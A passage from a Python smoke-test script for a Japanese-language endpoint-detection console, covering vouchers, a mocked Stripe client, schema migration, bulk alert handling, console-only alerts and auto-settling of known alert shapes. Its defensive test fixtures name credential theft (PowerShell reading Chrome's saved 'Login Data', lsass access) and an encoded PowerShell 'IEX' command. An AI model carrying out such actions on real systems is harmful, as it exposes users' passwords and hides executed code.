    check(checkouts(kind="points")[-1].amount == 1500, "a payment told again does not change what was kept")

    # --- the operator's command
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        rc = voucher.main(["issue", "--seats", "4", "--months", "6", "--points", "100", "--count", "2", "--note", "smoke"])
    shown = re.findall(r"番号 (\d+): ([A-Z2-9]{4}(?:-[A-Z2-9]{4}){3})", out.getvalue())
    out2 = io.StringIO()
    with contextlib.redirect_stdout(out2):
        rc2 = voucher.main(["list"])
        rc3 = voucher.main(["revoke", shown[0][0]])
        rc4 = voucher.main(["revoke", shown[0][0]])
    check(rc == 0 and len(shown) == 2 and shown[0][1] != shown[1][1] and "いまだけ" in out.getvalue()
          and ticket(int(shown[1][0])).seats == 4 and ticket(int(shown[1][0])).months == 6 and ticket(int(shown[1][0])).points == 100
          and rc2 == 0 and not any(c in out2.getvalue() for _, c in shown) and "…" + shown[1][1][-4:] in out2.getvalue()
          and "smoke" in out2.getvalue() and (rc3, rc4) == (0, 1) and ticket(int(shown[0][0])).revoked_at is not None,
          "the command makes codes and shows each once; its list shows no code, only the last 4 symbols; it takes an unused one back once")
    check("このコードは使えません" in typed(B, shown[0][1])[1], "a code the command took back is refused")
finally:
    billing.call = real_stripe
    billing._prices.clear()
    (settings.stripe_key, settings.stripe_webhook_secret, settings.stripe_price_pc, settings.stripe_price_points,
     settings.ai_tenants, settings.ai_per_pc, settings.ai_min) = keep_pay
    with SessionLocal() as s:           # the tests after this know nothing of vouchers
        s.query(Voucher).delete()
        s.commit()
    ratelimit._buckets.clear()

# --- the one place that talks to Stripe: how it asks, and what it makes of an answer
import io  # noqa: E402
import urllib.error  # noqa: E402
import urllib.request  # noqa: E402

asked = []
answer_with = {"do": lambda req: io.BytesIO(b'{"id":"price_pc"}')}


class _Resp(io.BytesIO):
    def __enter__(self): return self
    def __exit__(self, *a): return False


def fake_urlopen(req, timeout=None):
    asked.append((req.get_method(), req.full_url, dict(req.header_items()), req.data, timeout))
    return _Resp(answer_with["do"](req).read())


def http_error(code, body=b'{"error":{"type":"invalid_request_error","code":"resource_missing","message":"secret detail"}}'):
    def do(req):
        raise urllib.error.HTTPError(req.full_url, code, "x", {}, io.BytesIO(body))
    return do


def code_of(do, method="GET", path="prices/price_pc"):
    answer_with["do"] = do
    try:
        billing.call(method, path)
    except billing.Failed as exc:
        return exc.code
    return None


real_urlopen, urllib.request.urlopen = urllib.request.urlopen, fake_urlopen
keep_key = (settings.stripe_key, settings.stripe_version)
try:
    settings.stripe_key, settings.stripe_version = "rk_test_smoke", ""
    billing.call("POST", "checkout/sessions", {"mode": "payment", "line_items[0][price]": "price_pts", "success_url": "https://c.example/settings?s=plan&back=1"}, idem="co-abc")
    m, url, head, data, timeout = asked[-1]
    head = {k.lower(): v for k, v in head.items()}
    check(m == "POST" and url == "https://api.stripe.com/v1/checkout/sessions" and head["authorization"] == "Bearer rk_test_smoke"
          and head["idempotency-key"] == "co-abc" and "stripe-version" not in head and timeout == billing.TIMEOUT_S
          and data == b"mode=payment&line_items%5B0%5D%5Bprice%5D=price_pts&success_url=https%3A%2F%2Fc.example%2Fsettings%3Fs%3Dplan%26back%3D1",
          "a request to Stripe: its own address, the key in the header, the fields as a form, a word that makes a repeat harmless")
    settings.stripe_version = "2026-01-01.test"
    billing.call("GET", "subscriptions/sub_1")
    m, url, head, data, _ = asked[-1]
    check(m == "GET" and url == "https://api.stripe.com/v1/subscriptions/sub_1" and data is None
          and {k.lower(): v for k, v in head.items()}.get("stripe-version") == "2026-01-01.test",
          "a question to Stripe carries no body, and the version of the API when the operator has fixed one")
    check([code_of(http_error(c)) for c in (401, 403, 400, 404, 402, 409, 429, 500, 503)]
          == ["auth", "auth", "refused", "refused", "refused", "busy", "busy", "busy", "busy"]
          and code_of(http_error(400, b"<html>")) == "refused"
          and code_of(lambda req: (_ for _ in ()).throw(urllib.error.URLError("down"))) == "busy"
          and code_of(lambda req: (_ for _ in ()).throw(TimeoutError())) == "busy"
          and code_of(lambda req: io.BytesIO(b"not json")) == "busy" and code_of(lambda req: io.BytesIO(b"[1]")) == "answer"
          and code_of(lambda req: io.BytesIO(b'{"id":"x"}')) is None,
          "Stripe's refusals, its being busy or unreachable, and an answer that is not one: each becomes a plain reason, never a crash")
finally:
    urllib.request.urlopen = real_urlopen
    settings.stripe_key, settings.stripe_version = keep_key

# --- a database created before these columns existed gets them added at startup ---
from sqlalchemy import create_engine, inspect, text  # noqa: E402
from app.db import ensure_columns  # noqa: E402
old = pathlib.Path("smoke_old.db")
if old.exists():
    old.unlink()
eng_old = create_engine(f"sqlite:///./{old.name}")
with eng_old.begin() as c:
    c.execute(text("CREATE TABLE tenant (id INTEGER PRIMARY KEY, name VARCHAR(120), created_at DATETIME)"))
    c.execute(text("CREATE TABLE agent (id INTEGER PRIMARY KEY, tenant_id INTEGER, hostname VARCHAR(255))"))
    c.execute(text('CREATE TABLE "user" (id INTEGER PRIMARY KEY, tenant_id INTEGER, email VARCHAR(255), role VARCHAR(20))'))
    c.execute(text("CREATE TABLE alert (id INTEGER PRIMARY KEY, tenant_id INTEGER, agent_id INTEGER, level VARCHAR(20))"))
    c.execute(text("CREATE TABLE command (id INTEGER PRIMARY KEY, tenant_id INTEGER, agent_id INTEGER, kind VARCHAR(32))"))
    c.execute(text("INSERT INTO tenant (id, name) VALUES (1, 'old')"))
    c.execute(text("INSERT INTO \"user\" (id, tenant_id, email, role) VALUES (1, 1, 'old@acme.test', 'owner')"))
    c.execute(text("INSERT INTO alert (id, tenant_id, agent_id, level) VALUES (1, 1, 1, 'high')"))
added = ensure_columns(eng_old)
cols = {c["name"] for c in inspect(eng_old).get_columns("tenant")}
check(sorted(added) == ["agent.diag", "agent.diag_at", "agent.display_name", "agent.dup_at", "agent.dup_hw", "agent.hw_id", "agent.hw_seen_at",
                        "agent.isolated", "agent.net_policy", "agent.os_id", "agent.purpose", "agent.purpose_held", "agent.purpose_said_at", "agent.purpose_wish", "agent.removed_at", "agent.rules_version", "agent.sensor", "agent.terms_at", "agent.terms_ver",
                        "agent.update_first", "agent.update_note", "agent.update_note_at",
                        "alert.act", "alert.private", "alert.quiet_id", "alert.resolution", "alert.resolve_note", "alert.resolved_at", "alert.resolved_by", "alert.status",
                        "command.sent_at",
                        "tenant.ai_on", "tenant.ai_points", "tenant.auto_update", "tenant.contact_name", "tenant.contact_phone",
                        "tenant.net_policy", "tenant.net_release", "tenant.notice", "tenant.notice_at", "tenant.notify_email", "tenant.share_at", "tenant.share_said_at", "tenant.solo",
                        "user.disabled", "user.lang", "user.name"]
      and {"contact_name", "contact_phone", "notify_email", "auto_update", "notice", "notice_at"} <= cols, "ensure_columns adds the new columns to an old database")
with eng_old.connect() as c:
    check(c.execute(text("SELECT contact_name FROM tenant WHERE id=1")).scalar() == "",
          "existing rows read back an empty contact")
    check(c.execute(text("SELECT auto_update FROM tenant WHERE id=1")).scalar() == 1,
          "an organization from before these columns updates by itself")
    check(c.execute(text("SELECT status FROM alert WHERE id=1")).scalar() == "open"
          and c.execute(text('SELECT disabled FROM "user" WHERE id=1')).scalar() == 0,
          "existing alerts read back as open, existing users as enabled")
check(ensure_columns(eng_old) == [], "ensure_columns is idempotent")
# another worker adds the column between our check and our ALTER: not an error.
# Simulated by a first look that does not yet see 'sensor' although it is there.
import app.db as appdb  # noqa: E402
real_inspect = appdb.inspect
calls = {"n": 0}
def stale_inspect(bind):
    calls["n"] += 1
    insp = real_inspect(bind)
    if calls["n"] > 1:
        return insp
    class Stale:
        def has_table(self, t): return insp.has_table(t)
        def get_columns(self, t): return [c for c in insp.get_columns(t) if c["name"] != "sensor"]
    return Stale()
appdb.inspect = stale_inspect
try:
    check(ensure_columns(eng_old) == [] and calls["n"] == 2,
          "ensure_columns tolerates a column added by another worker meanwhile")
finally:
    appdb.inspect = real_inspect
eng_old.dispose()
old.unlink()

# --- 「個人で使う」: chosen when signing up, changed in the settings
SOLO = TestClient(app)
t = csrf(SOLO, "/signup")
check('name="use" value="solo"' in SOLO.get("/signup").text and 'name="use" value="org" checked' in SOLO.get("/signup").text,
      "signing up asks how it will be used; an organization unless one says otherwise")
r = SOLO.post("/signup", data={"org": "山田", "email": "solo@yamada.example", "password": "password-SOLO1", "use": "solo", "csrf": t}, follow_redirects=False)
with SessionLocal() as s:
    solo_tenant = s.query(Tenant).filter(Tenant.name == "山田").one()
    check(r.status_code == 303 and solo_tenant.solo == 1, "one who signs up to use it alone is marked so")
    check(s.query(Tenant).filter(Tenant.name == "AcmeA").one().solo == 0, "...and nobody else is")
page = SOLO.get("/settings?s=staff").text
check("個人で使っています" in page and 'value="solo" checked' in page and "担当者の連絡先" not in page and "職員へのお知らせ" not in page,
      "alone, the settings do not ask for a contact or a message to the staff: there is neither")
check("連絡先" not in "".join(re.findall(r'class="todo[^>]*>.*?</', SOLO.get("/").text, flags=re.S)) and "担当者の連絡先を登録" not in SOLO.get("/").text,
      "...and the first page does not ask for one")
post(SOLO, "/settings/use", "/settings?s=staff", use="org")
page = SOLO.get("/settings?s=staff").text
with SessionLocal() as s:
    check(s.get(Tenant, solo_tenant.id).solo == 0 and "担当者の連絡先" in page and 'value="org" checked' in page,
          "the settings turn it into an organization (and back)")
r = SOLO.post("/settings/use", data={"use": "solo", "csrf": "x"}, follow_redirects=False)
with SessionLocal() as s:
    check(s.get(Tenant, solo_tenant.id).solo == 0, "without the CSRF word nothing changes")

# --- rules made from Sigma rules: a match names the author, and the console lists where each came from
from app.plain import CREDITS  # noqa: E402
theirs = sorted(k for k, v in RULE_TEXTS.items() if v.get("author"))
ours = [k for k, v in RULE_TEXTS.items() if not v.get("author")]
check(len(theirs) > 300 and all(k.startswith("sigma_") for k in theirs) and not [k for k in ours if k.startswith("sigma_")]
      and all(RULE_TEXTS[k]["source"].startswith("https://github.com/SigmaHQ/sigma/blob/") and RULE_TEXTS[k]["license"] == "DRL-1.1"
              for k in theirs),
      f"every rule made from Sigma names its author, its source and its licence ({len(theirs)}); ours name none")
check("credit" in explain(theirs[0], "process_creation", "low") and "credit" not in explain("ps_encoded_hidden", "process_creation", "high"),
      "the words of an お知らせ carry the author for a rule made from Sigma, and only for one")
check(0 < len(CREDITS) <= len(theirs) and len({c["source"] for c in CREDITS}) == len(CREDITS),
      f"the list of sources has one line for each Sigma rule ({len(CREDITS)})")
sig = theirs[0]
with SessionLocal() as s:
    sig_agent = s.query(Agent).filter(Agent.removed_at.is_(None)).order_by(Agent.id).first()
    sig_user = s.query(User).filter(User.tenant_id == sig_agent.tenant_id).order_by(User.id).first()
    row = Alert(tenant_id=sig_agent.tenant_id, agent_id=sig_agent.id, ts="2026-12-28T09:00:00.000Z", host="WIN-A", rule_id=sig,
                title="A Sigma rule", level="low", category="process_creation", event_id=1, fields_json="{}")
    s.add(row)
    s.commit()
    sig_alert, sig_owner = row.id, sig_user.email
SIG = next((c for c in (A, B, SOLO) if c.get(f"/alerts/{sig_alert}", follow_redirects=False).status_code == 200), None)
check(SIG is not None, f"somebody of that organization opens the お知らせ of a rule made from Sigma ({sig_owner})")
if SIG is not None:
    page = visible(SIG.get(f"/alerts/{sig_alert}").text)
    check("定義の出どころ" in page and RULE_TEXTS[sig]["author"] in page and "出典の一覧" in page,
          "its page says where the rule is from and who wrote it")
    check("定義の出どころ" not in visible(SIG.get(f"/alerts/{first_alert_id}").text) if SIG is A else True,
          "...and the page of one of our own rules does not")
    r = SIG.get("/credits")
    page = visible(r.text)
    check(r.status_code == 200 and "Detection Rule License" in page and CREDITS[0]["author"] in page and CREDITS[-1]["title"] in page
          and r.text.count("<tr>") == len(CREDITS) + 1 and not [w for w in JARGON if w in page],
          "the list of sources: every Sigma rule with its author and its link, the licence, no jargon")
check(TestClient(app).get("/credits", follow_redirects=False).status_code in (302, 303, 307), "...behind the login like the rest")
with SessionLocal() as s:
    s.query(Alert).filter(Alert.id == sig_alert).delete()
    s.commit()

# --- all of a PC's open notices marked as dealt with at once: at the console, and - alone - on the PC's own page
from app import attention as ATT  # noqa: E402
post(SOLO, "/settings/use", "/settings?s=staff", use="solo")
d_key = TestClient(app).post("/api/v1/enroll", json={"token": make_token(SOLO), "hostname": "WIN-YAMADA"}).json()["agent_key"]
D_AUTH = {"Authorization": f"Bearer {d_key}"}
def d_send():
    r = TestClient(app).post("/api/v1/alerts", headers=D_AUTH, json={"alerts": [
        alert("ps_encoded_hidden", "t", "high", Image="C:\\x\\a.exe"), alert("ps_encoded_hidden", "t", "high", Image="C:\\x\\a.exe"),
        alert("proc_whoami", "t", "medium", Image="C:\\x\\b.exe"), alert("sheepdog_test_detection", "t", "low")]})
    return r.status_code
def d_beat():
    return TestClient(app).post("/api/v1/heartbeat", headers=D_AUTH, json={"version": "1.0.2.24"}).json()["open_important"]
def d_rows():
    with SessionLocal() as s:
        return sorted((a.level, a.status, a.resolution, a.resolve_note, a.resolved_by is not None)
                      for a in s.query(Alert).filter(Alert.agent_id == d_id))
with SessionLocal() as s:
    d_id = s.query(Agent).filter(Agent.hostname == "WIN-YAMADA").one().id
    d_tid = s.query(Agent).filter(Agent.hostname == "WIN-YAMADA").one().tenant_id
check(d_send() == 200 and d_beat() == "1", "a PC of one person with something important open: it is told so")
hist = f"/pcs/{d_id}/hist"
page = visible(SOLO.get(hist).text)
check("対応待ちが 2 件あります (うち重要 1 件)" in page and f'href="{hist}/all"' in SOLO.get(hist).text and "すべて対応済みにする" in page,
      "the PC's detections say how many wait (a rule counts once) and offer to mark them all")
r = SOLO.get(hist + "/all")
page = visible(r.text)
check(r.status_code == 200 and "対応待ち 2 件" in page.replace("\n", " ").replace("  ", " ") or ("2 件" in page and "うち重要" in page and "うち確認" in page),
      "before that: a page that says how many, and how many of them are important")
check("問題ない操作だった" in page and "対応した" in page and "キャンセル" in page and "お知らせは消えません" in page and not [w for w in JARGON if w in page],
      "...asks which kind of dealt-with, can be left, and has no jargon")
r = SOLO.post(hist + "/all", data={"resolution": "benign", "csrf": "x"}, follow_redirects=False)
check(r.status_code == 303 and all(row[1] == "open" for row in d_rows()), "without the CSRF word nothing is marked")
r = post(SOLO, hist + "/all", hist + "/all", resolution="everything")
check(r.status_code == 303 and all(row[1] == "open" for row in d_rows()), "a kind that is not one of the two: nothing is marked")
r = TestClient(app).post(hist + "/all", data={"resolution": "benign", "csrf": "x"}, follow_redirects=False)
check(r.status_code in (302, 303, 307, 401) and all(row[1] == "open" for row in d_rows()), "nobody who is not signed in does it")
r = post(A, hist + "/all", "/pcs", resolution="benign")
check(all(row[1] == "open" for row in d_rows()), "another organization's administrator cannot do it for this PC")
r = post(SOLO, hist + "/all", hist + "/all", resolution="benign")
rows = d_rows()
check(r.status_code == 303 and [row[:2] for row in rows] == [("high", "resolved"), ("high", "resolved"), ("low", "open"), ("medium", "resolved")]
      and all(row[2:] == ("benign", ATT.BULK_NOTE, True) for row in rows if row[1] == "resolved"),
      "marking them all: the important ones and the ones to check, with who did it and a note; a low one stays as it was")
check(d_beat() == "0", "...and the PC is told that nothing important is open any more")
page = visible(SOLO.get(hist).text)
check("2 件をまとめて対応済みにしました" in page and "このパソコンの画面から" not in page and "解除する" in page and "対応待ちが" not in page,
      "the detections then say that this was done, and offer to put them back")
with SessionLocal() as s:
    stamp = ATT.last_bulk(s, d_tid, d_id, utcnow())["stamp"]
r = post(SOLO, hist + "/all/undo", hist, at=str(stamp + 1))
check(all(row[1] == "resolved" for row in d_rows() if row[0] != "low"), "putting back with another time than the last marking's: nothing")
r = post(SOLO, hist + "/all/undo", hist, at=str(stamp))
check(r.status_code == 303 and all(row[1:] == ("open", "", "", False) for row in d_rows()) and d_beat() == "1",
      "putting them back: all open again as before, and the PC hears it")

# the person at the PC, alone: the PC's own page asks (POST /api/v1/dealt with the PC's key)
r = TestClient(app).post("/api/v1/dealt", json={})
check(r.status_code in (401, 403) and all(row[1] == "open" for row in d_rows()), "without a PC's key: refused")
with SessionLocal() as s:
    before_a = s.query(Alert).filter(Alert.tenant_id == a_tid, Alert.status == "open").count()
r = agent.post("/api/v1/dealt", headers=AUTH, json={})
with SessionLocal() as s:
    check(r.status_code == 403 and s.query(Alert).filter(Alert.tenant_id == a_tid, Alert.status == "open").count() == before_a,
          "a PC of an organization with a contact: refused, nothing is marked (its people do not decide this)")
r = TestClient(app).post("/api/v1/dealt", headers=D_AUTH, json={})
rows = d_rows()
check(r.status_code == 200 and r.json() == {"ok": True, "n": "2"}
      and all(row[1:] == ("resolved", "handled", ATT.DEALT_NOTE, False) for row in rows if row[0] != "low")
      and [row[1] for row in rows if row[0] == "low"] == ["open"],
      "one person's own PC: its open お知らせ are marked, with a note that says it was from the PC's page")
check(d_beat() == "0", "...and its warning comes down with the next heartbeat")
check(TestClient(app).post("/api/v1/dealt", headers=D_AUTH, json={}).json() == {"ok": True, "n": "0"}, "asked again with nothing open: nothing, and it says so")
page = visible(SOLO.get(hist).text)
check("このパソコンの画面から、2 件をまとめて対応済みにしました" in page and "解除する" in page,
      "the console says that it was done from the PC, and can put it back")
with SessionLocal() as s:
    stamp = ATT.last_bulk(s, d_tid, d_id, utcnow())["stamp"]
post(SOLO, hist + "/all/undo", hist, at=str(stamp))
check(all(row[1] == "open" for row in d_rows()) and d_beat() == "1", "...which opens them again")
with SessionLocal() as s:
    old = utcnow() - ATT.BULK_UNDO - dt.timedelta(minutes=1)
    ATT.deal_with_all(s, d_tid, d_id, "handled", None, ATT.DEALT_NOTE, old)
    s.commit()
    check(ATT.last_bulk(s, d_tid, d_id, utcnow()) is None, "after a day the offer to put them back is gone")
check("解除する" not in visible(SOLO.get(hist).text), "...from the page too")
post(SOLO, "/settings/use", "/settings?s=staff", use="org")
check(d_send() == 200 and TestClient(app).post("/api/v1/dealt", headers=D_AUTH, json={}).status_code == 403 and d_beat() == "1",
      "back to an organization: the PC's page can no longer do it")
with SessionLocal() as s:
    s.query(Alert).filter(Alert.agent_id == d_id).delete()
    s.commit()

# --- a notice that is for the console only ("private = yes" in the PC's rules, said with the alert): neither
#     what the PC is told nor the mail says what was found - also by a server that has never heard of the rule
from app import known as KN, plain as PL, quiet as QT  # noqa: E402
ONLY = "console_only_test"
def only(level="high", **over):
    return {**alert(ONLY, "A title from the PC", level, category="program_seen", Image="C:\\ProgramData\\wlnk\\helper.exe", Signer="Known Maker",
                    Names="Known Maker | Known Tool", StartName="wlnksvc", Where="service"), "private": True, **over}
def told_pc():
    a = TestClient(app).post("/api/v1/heartbeat", headers=D_AUTH, json={"version": "1.0.2.32", "settled": 2}).json()
    return a["open_important"], a["settled"]
def mailed(*alerts):
    """(what the server answered, the mails it sent), with the hour's mails of before not counted"""
    keep, out = (settings.smtp_host, settings.smtp_from, mailer.transport), []
    settings.smtp_host, settings.smtp_from, mailer.transport = "smtp.test", "sheepdog@console.test", out.append
    with SessionLocal() as s:
        s.query(Notification).filter(Notification.tenant_id == d_tid).delete()
        s.commit()
    try:
        r = TestClient(app).post("/api/v1/alerts", headers=D_AUTH, json={"alerts": list(alerts)})
    finally:
        settings.smtp_host, settings.smtp_from, mailer.transport = keep
    return r.json(), out
check(ONLY not in PL.RULE_TEXTS and ONLY not in PL.PRIVATE, "(a rule this server does not know)")
post(SOLO, "/settings/use", "/settings?s=staff", use="solo")
before = told_pc()
said, only_mail = mailed(only())
with SessionLocal() as s:
    row = s.query(Alert).filter(Alert.agent_id == d_id, Alert.rule_id == ONLY).one()
    only_id, only_state, only_flag, only_shape = row.id, row.status, row.private, KN._of_alert(row)
check(said == {"stored": 1} and only_state == "open" and only_flag == 1 and only_shape is None, "what such a rule found is stored, waits for a person, and is never settled by its shape")
check(told_pc() == before and before[0] == "0", "the PC is told nothing of it: not that something is open, nor a line about it")
body = only_mail[0].get_content() if len(only_mail) == 1 else ""
words = (str(only_mail[0]["Subject"]) if only_mail else "") + body
check(len(only_mail) == 1 and "管理画面で確かめてほしいことがあります" in words and "別の端末" in body and f"/alerts/{only_id}" in body
      and not [w for w in (PL.explain(ONLY, "program_seen")["title"], "A title from the PC", "helper", "Known", "wlnk", ONLY) if w in words],
      "the mail says that there is something to look at from another device, and not what")
page = visible(SOLO.get(f"/alerts/{only_id}").text)
check("管理画面にだけ出しています" in page and 'id="private"' in SOLO.get(f"/alerts/{only_id}").text and "まだ止めたり消したりせず" in page
      and "支援団体か警察" in page and "パソコンの画面に知らせが出ます" in page and all(w in page for w in ("Known Maker | Known Tool", "wlnksvc", "署名した会社"))
      and not [w for w in JARGON if w in page],
      "the console says what was found, and what not to do before talking to the person")
check(f"/alerts/{only_id}" in SOLO.get("/alerts").text, "...and lists it among what is to be handled")
check(d_send() == 200 and TestClient(app).post("/api/v1/dealt", headers=D_AUTH, json={}).json() == {"ok": True, "n": "2"},
      "\"all of it is dealt with\" from the PC's own page: the others, and the count does not give it away")
with SessionLocal() as s:
    check(s.get(Alert, only_id).status == "open" and ATT.waiting(s, d_tid, d_id)["n"] == 0 and d_id in ATT.agents(s, d_tid),
          "...it stays open, and the console's list of PCs still says that something was found")
    check(not QT.can_except("medium", ONLY, 1) and QT.can_except("medium", ONLY) and QT.can_except("medium", "proc_whoami"),
          "no standing \"no problem\" for such a notice, whatever its level")
before = told_pc()      # (what was dealt with above is in it)
said, only_mail = mailed(only("medium"))
check(said == {"stored": 1} and not only_mail and told_pc() == before and ONLY not in str(before), "one that is only to be checked: no mail, and the PC hears nothing of it either")
check({n["private"] for n in (PL.explain(ONLY, "program_seen"), PL.explain(ONLY, "program_seen", "", 1))} == {False, True} and PL.is_private(ONLY, 1) and not PL.is_private(ONLY, 0),
      "it is what came with the notice that says so")
# (the definitions that are kept apart bring what is to be checked about them)
_extra = pathlib.Path(__file__).resolve().parents[2] / "extra" / "smoke_extra.py"
check(bool(PL.EXTRA) == _extra.exists(), "app/extra.json is there where the extra folder is, and only there")
if _extra.exists():
    exec(compile(_extra.read_text(encoding="utf-8"), str(_extra), "exec"))
post(SOLO, "/settings/use", "/settings?s=staff", use="org")
with SessionLocal() as s:
    s.query(Alert).filter(Alert.agent_id == d_id).delete()
    s.commit()

# --- what was judged fine is remembered by its shape, and the next one of it is settled as it arrives (app/known.py)
from app import known as KN  # noqa: E402
from app.models import KnownShape, ShapeTenant  # noqa: E402
ratelimit._buckets.clear()
WORD = "\\??\\C:\\Program Files\\Microsoft Office\\Root\\Office16\\WINWORD.EXE"
def cache(user, folder, name):
    return f"\\Device\\HarddiskVolume3\\Users\\{user}\\AppData\\Local\\Microsoft\\Windows\\INetCache\\IE\\{folder}\\{name}"
def kn(rule="office_drops_executable", level="high", category="file_event", **fields):
    return alert(rule, "t", level, category, **fields)
s1 = KN.of("office_drops_executable", "high", {"Image": WORD, "Signer": "Microsoft Corporation", "TargetFilename": cache("taro", "A1B2C3D4", "hrd.min[1].js")})
s2 = KN.of("office_drops_executable", "high", {"Image": "C:\\Program Files\\Microsoft Office\\root\\Office16\\winword.exe", "Signer": "Microsoft Corporation",
                                                "TargetFilename": cache("suzuki", "A1B2C3D4", "hrd.min[2].js").replace("\\Device\\HarddiskVolume3", "C:")})
s3 = KN.of("office_drops_executable", "high", {"Image": WORD, "Signer": "Microsoft Corporation", "TargetFilename": cache("taro", "A1B2C3D4", "jquery-1.12.4.1.min[1].js")})
check(s1 is not None and s1 == s2 and s1.key == s2.key and s1.place == "\\users\\*\\appdata\\local\\microsoft\\windows\\inetcache\\ie\\*"
      and s1.name == "hrd.min[*].js" and s1.ext == ".js" and s3.key != s1.key and s3.wide == s1.wide and s1.wide,
      "the shape of a file: the drive, the user, the cache folder and the counter are taken out; another name is another shape in the same folder")
check(KN.of("office_drops_executable", "high", {"Image": WORD, "TargetFilename": cache("a", "A1B2C3D4", "x.js")}) is None
      and KN.of("office_drops_executable", "informational", {"Image": WORD, "Signer": "M", "TargetFilename": cache("a", "A1B2C3D4", "x.js")}) is None
      and KN.of("office_drops_executable", "low", {"Image": WORD, "Signer": "M", "TargetFilename": cache("a", "A1B2C3D4", "x.js")}) is not None
      and KN.of("proc_lsass_access", "high", {"SourceImage": WORD, "SourceSigner": "M", "TargetImage": "C:\\Windows\\System32\\lsass.exe"}) is None
      and KN.of("ransom_note", "critical", {"Image": WORD, "Signer": "M", "TargetFilename": "C:\\Users\\a\\Desktop\\README.txt"}) is None
      and KN.of("office_drops_executable", "high", {"Image": WORD, "Signer": "M"}) is None,
      "no shape: an unsigned program, a rule too heavy to settle by itself, a level the console does not list, nothing it touched (one that is only recorded has one)")
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
b_theft = {"Image": PS, "Signer": "Microsoft Corporation", "TargetFilename": "C:\\Users\\a\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data",
           "Reach": "deep", "Reader": "tool", "Browsers": "chrome", "Kinds": "passwords,logins"}
b_scan = KN.of("browser_store_wide_signed", "medium", {**b_theft, "Image": "C:\\Program Files\\ESET\\ekrn.exe", "Signer": "ESET, spol. s r.o.", "Reader": "signed", "Reach": "many"})
check(KN.of("browser_store_theft", "high", b_theft) is None and b_scan is not None and b_scan.name == "login data"
      and b_scan.place == "\\users\\*\\appdata\\local\\google\\chrome\\user data\\default",
      "the browser's saved passwords swept by a tool is never settled by its shape; a signed scanner reading them widely can be")
from app import plain as _pl  # noqa: E402
check("まとめて読まれました" in _pl.RULE_TEXTS["browser_store_theft"]["ja"] and "切り離し" in _pl.RULE_TEXTS["browser_store_theft"]["do"]
      and "署名のあるアプリ" in _pl.RULE_TEXTS["browser_store_read_signed"]["ja"] and "credential_read" in _pl._BY_CATEGORY,
      "the console has the words for a program that read the browser's saved passwords")

c1 = KN.of("ps_encoded", "medium", by_claude())
c2 = KN.of("ps_encoded", "medium", by_claude(CommandLine="pwsh  -EncodedCommand   SQBFAFgA"))
c3 = KN.of("ps_encoded", "medium", by_claude(CommandLine="pwsh -EncodedCommand sqbfafga"))
check(c1.key == c2.key and c1.key != c3.key and c1.name.startswith("cmd:") and "SQBF" not in c1.name and not c1.wide,
      "the shape of a command: the command itself, hashed (spacing aside); a letter of another case is another command")

KT = TestClient(app)
signup(KT, "台帳の団体", "known@example.org", "known-password-1")
with SessionLocal() as s:
    k_tid = s.query(User).filter(User.email == "known@example.org").one().tenant_id
k_key = TestClient(app).post("/api/v1/enroll", json={"token": make_token(KT), "hostname": "WIN-HANAKO"}).json()["agent_key"]
K_AUTH = {"Authorization": f"Bearer {k_key}"}
def k_send(*alerts, auth=None):
    r = TestClient(app).post("/api/v1/alerts", headers=auth or K_AUTH, json={"alerts": list(alerts)})
    assert r.status_code == 200, r.text
def k_rows(tid=None):
    with SessionLocal() as s:
        return [(a.id, a.status, a.resolution, a.resolve_note) for a in s.query(Alert).filter(Alert.tenant_id == (tid or k_tid)).order_by(Alert.id)]
def k_shape(shape):
    with SessionLocal() as s:
        r = s.query(KnownShape).filter(KnownShape.key == shape.key).first()
        return None if r is None else (r.fine_person, r.fine_ai, r.bad, r.tenants, r.auto, r.state)
hrd = dict(Image=WORD, Signer="Microsoft Corporation", TargetFilename=cache("taro", "A1B2C3D4", "hrd.min[1].js"))
jq = dict(Image=WORD, Signer="Microsoft Corporation", TargetFilename=cache("taro", "A1B2C3D4", "jquery-1.12.4.1.min[1].js"))
k_send(kn(**hrd))
k_first = k_rows()[-1]
check(k_first[1:3] == ("open", "") and k_shape(s1) is None, "the first of a shape waits for somebody, like any other")
r = post(KT, f"/alerts/{k_first[0]}/resolve", f"/alerts/{k_first[0]}", resolution="benign", note="Office365 利用中")
check(r.status_code == 303 and k_rows()[-1][1:3] == ("resolved", "benign") and k_shape(s1) == (1, 0, 0, 1, 0, ""),
      "a person says it was fine: its shape is in the ledger, once, for one organization")
k_send(kn(**{**hrd, "TargetFilename": cache("hanako", "Z9Y8X7W6", "hrd.min[3].js")}), kn(**jq))
rows = k_rows()
check(rows[-2][1:] == ("resolved", "known", KN.NOTE_OWN_PERSON) and rows[-1][1:3] == ("open", "") and k_shape(s1) == (1, 0, 0, 1, 1, ""),
      "the next one of that shape - another user, another cache folder - is stored as settled, with no reading; another file name is not")
with SessionLocal() as s:
    from app.models import Notification  # noqa: E402
    n_mail = s.query(Notification).filter(Notification.tenant_id == k_tid).count()
k_send(kn(**hrd))
with SessionLocal() as s:
    check(s.query(Notification).filter(Notification.tenant_id == k_tid).count() == n_mail and k_rows()[-1][2] == "known",
          "...and nobody is mailed about one that was settled as it came")
page = visible(KT.get(f"/alerts/{k_rows()[-1][0]}").text)
check("自動で対応済みにしました" in page and KN.NOTE_OWN_PERSON in page and "人も AI も確かめていません" in page and "対応待ちに戻す" in page
      and not [w for w in JARGON if w in page], "its page says how it was settled and that nobody looked, and offers to put it back")
check("前と同じ形なので対応済み" in page, "...and it is told apart from what a person dealt with")
# another organization: nothing of this is theirs
k_send(kn(**hrd), auth=D_AUTH)
with SessionLocal() as s:
    other = s.query(Alert).filter(Alert.agent_id == d_id).order_by(Alert.id.desc()).first()
    check((other.status, other.resolution) == ("open", ""), "another organization's alert of the same shape waits: one organization's word is its own")
# put back: the shape is not settled by itself any more
known_id = k_rows()[-1][0]
r = post(KT, f"/alerts/{known_id}/reopen", f"/alerts/{known_id}")
k_send(kn(**hrd))
check(r.status_code == 303 and k_rows()[-1][1:3] == ("open", "") and k_shape(s1)[2] == 1,
      "a person puts one back: the next of that shape waits again, and the ledger counts a 'bad'")
# the operator approves a shape for everybody; only the operator can
post(KT, f"/alerts/{rows[-1][0]}/resolve", f"/alerts/{rows[-1][0]}", resolution="benign")
with SessionLocal() as s:
    jq_row = s.query(KnownShape).filter(KnownShape.key == s3.key).one()
    hrd_row = s.query(KnownShape).filter(KnownShape.key == s1.key).one()
    check(KN.decide(s, hrd_row.id, "ok", "smoke") is None and KN.decide(s, 10 ** 9, "ok", "smoke") is None
